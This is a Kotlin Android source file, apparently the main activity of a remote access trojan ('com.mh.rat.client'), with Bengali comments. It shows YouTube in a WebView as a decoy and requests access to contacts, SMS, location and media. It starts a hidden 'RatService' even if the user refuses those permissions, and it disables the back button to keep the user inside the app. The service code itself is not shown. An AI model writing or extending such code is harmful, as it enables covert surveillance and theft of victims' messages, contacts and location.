package com.mh.rat.client

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.webkit.WebView
import android.webkit.WebViewClient
import android.webkit.WebSettings
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val PERMS = mutableListOf(
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION
    ).apply {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    private val REQ = 1001

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val web = WebView(this)
        val settings: WebSettings = web.settings
        settings.javaScriptEnabled = true
        settings.domStorageEnabled = true
        settings.mediaPlaybackRequiresUserGesture = false
        settings.mixedContentMode = WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
        web.webViewClient = WebViewClient()
        web.loadUrl("https://m.youtube.com")
        setContentView(web)

        if (!hasAllPerms()) {
            ActivityCompat.requestPermissions(this, PERMS, REQ)
        } else {
            startRat()
        }
    }

    private fun hasAllPerms(): Boolean {
        return PERMS.all {
            ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ) {
            // Permission দিলে বা না দিলেও service চালু করব (যতটুকু পাওয়া যায়)
            startRat()
        }
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(i)
        } else {
            startService(i)
        }
    }

    override fun onBackPressed() {
        // Back press block — YouTube থেকে বের হতে দিব না সহজে
    }
}
